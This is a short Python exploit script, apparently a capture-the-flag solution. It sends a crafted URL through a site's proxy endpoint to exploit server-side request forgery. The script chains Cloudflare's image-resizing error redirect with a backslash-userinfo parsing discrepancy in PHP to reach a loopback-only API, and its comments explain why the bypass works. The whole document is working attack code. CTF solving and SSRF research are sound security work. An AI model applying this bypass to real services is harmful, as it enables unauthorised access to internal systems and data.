#!/usr/bin/env python3
from urllib.parse import quote
from urllib.request import Request, urlopen


# The challenge's public site + its Cloudflare-fronted image host.
# These exact hostnames are load-bearing for the exploit (parser discrepancy),
# so they are shown as the placeholder pair the challenge used.
SITE = "proxydough.net"           # challenge web site  (redacted: real challenge domain)
IMG  = "img.proxydough.net"       # Cloudflare image host on the same zone

PROXY = f"https://{SITE}/api/proxy?url="

# Cloudflare's image-resizing endpoint treats the backslash as a path separator
# when checking that the source is in the SITE zone.  Its error redirect
# preserves the backslash, while PHP parses "...\\@127.0.0.1" as userinfo
# followed by the loopback host.
target = (
    f"https://{IMG}/cdn-cgi/image/onerror=redirect/"
    f"http://{SITE}\\@127.0.0.1/api/recipe.php"
)

request = Request(
    PROXY + quote(target, safe=""),
    headers={"User-Agent": "Mozilla/5.0"},
)
with urlopen(request, timeout=30) as response:
    print(response.read().decode())
